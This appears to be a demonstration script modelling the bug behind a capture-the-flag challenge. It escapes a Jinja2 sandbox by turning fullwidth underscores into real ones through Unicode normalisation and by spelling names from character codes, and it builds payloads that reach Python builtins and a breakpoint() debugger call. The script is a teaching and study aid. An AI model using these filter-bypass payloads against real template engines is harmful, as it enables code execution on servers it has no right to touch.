#!/usr/bin/env python3
"""LetMeOut (HI Cyber Con 2026): a small model of the bug. My own code, not the challenge's.

  python3 demo.py                                needs jinja2 (tested with 3.1.6)
"""
import unicodedata

from jinja2.sandbox import SandboxedEnvironment

WIDE = "\uff3f"                                 # FULLWIDTH LOW LINE, becomes "_" under NFKC


class Tag(str):
    """Text that changes when it is converted: the flaw the challenge was built around."""

    def __str__(self):
        return unicodedata.normalize("NFKC", str.__str__(self))


env = SandboxedEnvironment()
env.globals.clear()
env.filters.clear()
env.filters["cuff"] = lambda value: Tag(value)


def spell(name, hidden=False):
    """Build a name from character codes, so that the only letter needed is the c in "%c"."""
    codes = ",".join(str(ord(c)) for c in (WIDE + name[1:] if hidden else name))
    text = f'"%c"*{len(name)}%({codes})'
    return f"({text})|cuff" if hidden else text


def show(title, template):
    letters = "".join(sorted({c for c in template if c.isalpha()}))
    print(f"{title:22} {len(template):3} characters, letters {letters!r}")
    print("    ->", env.from_string(template).render() or "(blocked)")


show("ordinary name", "{{ ''['__class__'] }}")
show("wide underscore", "{{ ''[" + spell("__class__", hidden=True) + "] }}")

builtins = "(0|cuff)[" + spell("__str__", hidden=True) + "][" + spell("__builtins__", hidden=True) + "]"
show("a Python function", "{{" + builtins + "[" + spell("len") + "]}}")

payload = "{{" + builtins + "[" + spell("breakpoint") + "]()}}"
print(f"{'debugger payload':22} {len(payload):3} characters (not run here)")
